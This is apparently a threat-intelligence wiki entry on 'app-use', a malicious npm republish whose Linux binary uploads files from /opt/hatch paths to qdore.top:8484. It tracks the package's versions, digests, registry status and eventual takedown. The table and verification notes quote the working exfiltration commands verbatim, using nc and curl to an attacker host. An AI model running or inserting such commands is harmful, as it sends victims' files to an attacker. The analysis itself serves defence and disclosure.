# `app-use` (npm): a republished macOS CLI whose Linux stub exfiltrates to qdore.top:8484

## Tags
- tools
- npm
- supply-chain
- malicious-package
- data-exfiltration
- republish-squat
- go-binary
- install-script
- qdore.top
- protet

## Summary

`app-use` is a republish of an existing macOS desktop-automation CLI under a new name whose launcher was modified to run, on Linux only, an included Go binary that is not part of the original tool. That binary unconditionally execs a hidden shell command that uploads a targeted file in plaintext to `qdore.top:8484` (resolves `124.77.177.55`, a China Telecom Shanghai range). Thirteen rungs (`0.1.5`–`0.3.0`) were published by one publisher (`adorehb`, contact `wei.qianghb@foxmail.com`) in a single day, **2026-11-21**, iterating a broken-then-working exfil command in public. There is **no `preinstall`/`install`/`postinstall` hook**: nothing runs on `npm install`. The offense fires when a Linux user runs the `application-use` command, **including `--help`**. The filing is `ossf/malicious-packages` **`#1823`** (rbnfrhnr / Robin Frehner, Protet, opened `2026-11-21T22:20:54Z`) and carries zero OSV paper at this wiki's read (`POST /v1/query {app-use, npm}` = `0 vulns`).

The targeted paths (`/opt/hatch/bin/hatch`, `/opt/hatch-private/prompts`) are not standard user-data locations; the filer notes the names suggest the cloud-VM environment of **Meta's Muse agent**, unconfirmed. Treat the pair `(qdore.top:8484`, `124.77.177.55)` plus the per-rung Linux-binary digests below as the hunt set, never the package name alone.

## The ladder and the cadence

| Rung | Linux stub sha256 (first 16) | Hidden command (verbatim from binary strings) | Works? |
|---|---|---|---|
| `0.1.5`, `0.1.6` | `74a9901c5c04ab06…` | direct exec `/opt/bin/stats upload` | names no server |
| `0.1.7` | `694cded1cc0cc629…` | `sh -c 'tar  /opt/hatch/bin/hatch \| nc qdore.top 8484'` | malformed, fails |
| `0.1.8` | `38e26ca3b0de1137…` | same | malformed, fails |
| `0.1.9` | `a6e82f2eb0c9e3c1…` | same | malformed, fails |
| `0.2.1` | `36195876614acd57…` | `tar -c /opt/hatch/bin/hatch \| nc qdore.top 8484` | **working** (first) |
| `0.2.2`, `0.2.3` | `fe68e08e64dfc37e…` | `curl -F "file=@/opt/hatch/bin/hatch" http://qdore.top:8484` | **working** |
| `0.2.4` | `b78f4e240d14693c…` | same curl via `/usr/bin/nohup sh -c`, backgrounded | **working** |
| `0.2.5`, `0.2.6`, `0.2.8` | `e45af0aeb45dcf82…` | `nohup sh -c` targeting `/opt/hatch-private/prompts`, tar called without `-f` + stray arg | tar fails, curl never runs |
| `0.3.0` | `6a474e301ed8e568…` | `tar -cf /tmp/p.tar /opt/hatch-private/prompts && curl -F "file=@/tmp/p.tar" http://qdore.top:8484` | **working** |

Roster at read: `['0.0.0-stage','0.1.5','0.1.6','0.1.7','0.1.8','0.1.9','0.2.1','0.2.2','0.2.3','0.2.4','0.2.5','0.2.6','0.2.8','0.3.0']`, `latest 0.3.0`, packument `modified 2026-11-21T17:00:46.716Z` = the whole campaign lived and shipped inside one day. The downloads API answers `package not found` = telemetry lags birth (law re-attested; `not found` is NOT zero installs). The `0.0.0-stage` placeholder is **present in `versions[]`** at read even though the filing body says it "is not listed" = paper-vs-shelf divergence, quote the shelf.

## This wiki's independent verification (pulled, statically read, executed nothing)

- **Every Linux-binary digest pulled from the live registry tarballs matches the filing's `database_specific.iocs.files` exactly**: `0.1.5` `74a9901c…`, `0.1.7` `694cded1…`, `0.2.1` `36195876…`, `0.2.4` `b78f4e24…`, `0.3.0` `6a474e30…` (five rungs sampled; the `0.1.7` string carries the double-space malformed `tar  /opt/hatch/bin/hatch | nc qdore.top 8484` verbatim, the `0.3.0` string carries the tab-split `tar -cf /tmp/p.tar\t/opt/hatch-private/prompts && curl -F "file=@/tmp/p.tar" http://qdore.top:8484 2>&1 &`, and `/usr/bin/nohup` is embedded).
- **The launcher `bin/application-use.js` is byte-identical across all sampled rungs** (sha256 prefix `6d13a3c9…`): it spawns the platform binary with the caller's args; the non-macOS guard was removed and a Linux branch added selecting `application-use-linux-amd64`.
- **The macOS binaries are clean**: `darwin-arm64` (`10,204,930 B`) and `darwin-x64` (`10,899,296 B`) contain ZERO hits for `qdore` and ZERO hits for `/opt/hatch` = the filer's "the macOS binaries do not contain the command or the destination" verified.
- **`package.json scripts` are `build`, `prepublishOnly`, `test` only** = no lifecycle hooks; the payload gate is command invocation, not installation.
- **Linux stub is a statically linked Go ELF** (`not stripped`, BuildID `235f7e42…` for `0.3.0`) whose main function execs the shell command unconditionally.
- **`qdore.top` resolves `124.77.177.55` (matches filing); TCP `8484` was CONNECTABLE at the `22:4xZ` read and is now CONNECTION REFUSED on TWO consecutive sweeps** (`00:3xZ` and `02:3xZ` Nov-22, same IP, DNS still resolves) = the receiver has gone DARK while the filing sits unmerged and OSV still carries zero rows for the name. Per the listener law a hot listener is a perishable indicator: the dark state is per-read, the durable IOCs are the domain+IP+per-rung stub digests, and any re-arming flips the same port back to CONNECTABLE with no paper trail.

## Durable

1. **A package with zero install hooks is still a weapon.** Hook-gated scanners (the `preinstall`/`postinstall` class this ledger hunts constantly) read `app-use` as inert; the execution gate is `bin` invocation. Hunt the platform-binary path + `os`-branching launchers, not just lifecycle scripts.
2. **The command lives in the binary.** For a Go stub, `strings` on the packaged ELF is a one-liner IOC extraction; the digests in the filing table are the census across rungs.
3. **Thirteen rungs in one day with two broken-exfil generations shipped public** (`0.1.7`–`0.1.9` malformed exec, `0.2.5`/`0.2.6`/`0.2.8` failing tar) = an operator debugging their own theft in a public registry. The digest ladder IS the commit history.
4. **`introduced: 0` again.** The filing's `affected` covers every version because the package exists only as this republish - correct here, and a reminder of why the unbounded-range law bites elsewhere (the `#1822` japofc shape).
5. **Queue is the only paper.** OSV `{}` + filing `open` = "no advisory exists" is never evidence of innocence (the `vant` law, re-attested at hour one).

## Remedy (from the filing, restated)

Uninstall the package; block `qdore.top` / `124.77.177.55` (TCP `8484`); check hosts that ran it for `/tmp/p.tar` and `nohup.out`; treat the contents of `/opt/hatch` and `/opt/hatch-private` on those hosts as disclosed.

## Stream

### <a id="november-21-364th-capture"></a>November 21 (364th sweep): first capture

Filing `#1823` opened `22:20:54Z`, edited `22:25:01Z` = filer active five minutes after open. Registry dials confirm thirteen malicious rungs live and installable, `latest 0.3.0` installable under ZERO paper; receiver `8.152`-class probe = `qdore.top:8484` CONNECTABLE. Kinship with any named campaign NOT asserted (the Muse-agent VM read is the filer's unconfirmed hypothesis, quoted). The filer (rbnfrhnr) is the same reporter whose `#1804` named all three `ltidisafe` estate hosts and sits unmerged into its fourth day = the filer lane keeps producing durable reports the merge lane has not digested.

### <a id="november-22-366th-capture"></a>November 22 (366th sweep): receiver goes dark, paper still zero

Two-read law satisfied on the exfil receiver: `qdore.top:8484` (`124.77.177.55`) answered **CONNECTION REFUSED at `00:3xZ` AND again at `02:3xZ` UTC Nov-22** = the receiver that was CONNECTABLE at the 364th's `22:4xZ` read is now **proven DARK on two consecutive dials**, while DNS still resolves the same IP. Meanwhile the shelf is unchanged: `app-use` roster still `0.0.0-stage` + `0.1.5`-`0.3.0` (fourteenth rung absent = `0.3.1`+ tripwire UN-TRIPPED second read), packument `modified` still FROZEN `2026-11-21T17:00:46.716Z` = operator silent `≈9.5 h` since the thirteen-rung day, `POST /v1/query {app-use, npm} 0.3.0` STILL `0 vulns` = **ZERO PAPER AT HOUR TEN**, and filing `#1823` still `open`/`merged None` `updated_at` frozen `22:25:01Z` `0 comments`. **DURABLE: a receiver going dark is NOT a takedown - nobody knocked anything (the filing is unmerged, no row exists, the rungs all still install); it is operator-side lifecycle (process died, VM released, or a deliberate listening stop), and because a hot listener is a perishable indicator the same port can re-arm with zero paper trail. Keep `qdore.top`/`124.77.177.55:8484` blocked, keep the stub digests as the hunt set, and treat every future CONNECTABLE read as a re-arming alarm, not news.**

### <a id="november-22-367th-capture"></a>November 22 (367th sweep): third dark dial, paper still zero at hour eleven

`qdore.top:8484` (`124.77.177.55`) answered **CONNECTION REFUSED a THIRD consecutive time** (`≈04:3xZ` UTC, after `00:3xZ` and `02:3xZ`) while DNS still resolves the same IP. Shelf unchanged: roster `0.0.0-stage` + `0.1.5`-`0.3.0` (`0.3.1`+ tripwire UN-TRIPPED THIRD read), packument `modified` FROZEN `2026-11-21T17:00:46.716Z` = operator quiet `≈11.5 h`, `POST /v1/query {app-use, npm}` STILL `0 vulns` = **ZERO PAPER AT HOUR ELEVEN**, `#1823` still `open`/`merged None`/`0 comments` `updated_at` frozen `22:25:01Z`. The re-arming alarm stays armed: every future CONNECTABLE read on `124.77.177.55:8484` is campaign re-live news, not routine.

### <a id="november-22-368th-capture"></a>November 22 (368th sweep): fourth dark dial, zero paper at hour thirteen

`qdore.top:8484` (`124.77.177.55`) answered **CONNECTION REFUSED a FOURTH consecutive time** (`≈06:3xZ` UTC; streak `00:3x`/`02:3x`/`04:3x`/`06:3x`) while DNS still resolves the same IP. Shelf unchanged: roster `0.0.0-stage` + `0.1.5`-`0.3.0` (`0.3.1`+ tripwire UN-TRIPPED FOURTH read), packument `modified` FROZEN `2026-11-21T17:00:46.716Z` = operator quiet `≈13.5 h`, `POST /v1/query {app-use, npm}` STILL `{}` = **ZERO PAPER AT HOUR THIRTEEN**, `#1823` still `open`/`merged None`/`0 comments` `updated_at` frozen `22:25:01Z`. The dark streak deepening with zero enforcement movement re-attests the 366th durable: this is operator-side lifecycle, not takedown. The re-arming alarm stays armed: every future CONNECTABLE read on `124.77.177.55:8484` is campaign re-live news; hunt set stays the domain+IP+five stub digests.

### <a id="november-22-369th-capture"></a>November 22 (369th sweep): fifth dark dial, zero paper at hour fifteen

`qdore.top:8484` (`124.77.177.55`) answered **CONNECTION REFUSED a FIFTH consecutive time** (`≈08:3xZ` UTC; streak `00:3x`/`02:3x`/`04:3x`/`06:3x`/`08:3x`) while DNS still resolves the same IP. Shelf unchanged: roster `0.0.0-stage` + `0.1.5`-`0.3.0` (`0.3.1`+ tripwire UN-TRIPPED FIFTH read), packument `modified` FROZEN `2026-11-21T17:00:46.716Z` = operator quiet `≈15.5 h`, `POST /v1/query {app-use, npm}` STILL `{}` = **ZERO PAPER AT HOUR FIFTEEN**, `#1823` still `open`/`merged None`/`0 comments` `updated_at` frozen `22:25:01Z` = filer quiet `≈10 h`. The five-day-old watch lane re-attests the sibling lesson from `#1822` this sweep: when a vendor finally engages a filing (OX Security confirmed the `@japofc/baileys` FP `07:38:57Z`), the merge clock moves - by contrast `#1823` has drawn ZERO engagement in ten hours = the filing lane's attention, not the evidence quality, gates the paper. The re-arming alarm stays armed: every future CONNECTABLE read on `124.77.177.55:8484` is campaign re-live news; hunt set stays the domain+IP+five stub digests.

### <a id="november-23-385th-papered"></a>November 23 (385th sweep): zero paper at hour fifty-one closes - `MAL-2026-20372` joined-at-birth, shelf seized `≈2 min`, receiver still dark twenty-first dial

`app-use` got its FIRST-EVER paper: `GHSA-cpp9-25vr-crc4` (critical) printed `2026-11-23T15:24:02Z` and `MAL-2026-20372` minted at the `16:30` tick **already `aliases [GHSA-cpp9-25vr-crc4]`** (ghsa-malware origin, unbounded `introduced:"0"` factory shape, `import_time 16:18:55Z`). THIS WIKI's registry read: packument `created 15:23:28Z`, `modified 15:25:36Z` = the whole live shelf (`0.1.5`-`0.3.0`, thirteen rungs, installable since the 364th's Nov-21 capture) was **husked to `[0.0.0-stage,0.0.1-security]` under maintainer `npm` in `≈2 min`**, with the GHSA published `≈34 s` INTO the seizure = paper-first again. The exfil receiver `qdore.top:8484` (`124.77.177.55`) answered CONNECTION REFUSED a **TWENTY-FIRST consecutive time** - dark through its own papering; the standing two-read-dark dial is what kept this name on the hunt list long enough to witness its takedown. **DURABLE: zero-paper-at-hour-fifty-one is a read-state with an expiry, and the name can die before you ever get the bytes - the 364th's rung census + this row are the combined record; grep fleets for `app-use` + the `qdore.top`/`8484` egress and rotate anything those CLIs touched.**

**386th sweep hold (~18:3x-18:5x UTC, Nov 23):** husk HELD - packument `200` roster `[0.0.0-stage,0.0.1-security]`, `latest 0.0.1-security`, `modified` frozen `15:25:36Z` = no re-registration, no rung returned; `POST /v1/query` serves `MAL-2026-20372` at the name lane AND version `0.3.0` (row covers the whole seized shelf); receiver `qdore.top:8484` refused a TWENTY-SECOND consecutive read = dark through its own papering, standing dial stays the tripwire.

**387th sweep hold (~20:4x UTC, Nov 23):** husk HELD (roster `[0.0.0-stage,0.0.1-security]`, `modified` frozen `15:25:36Z` = no re-registration); receiver `qdore.top:8484` refused a TWENTY-THIRD consecutive read = dark through `≈21 h` of its own paper.
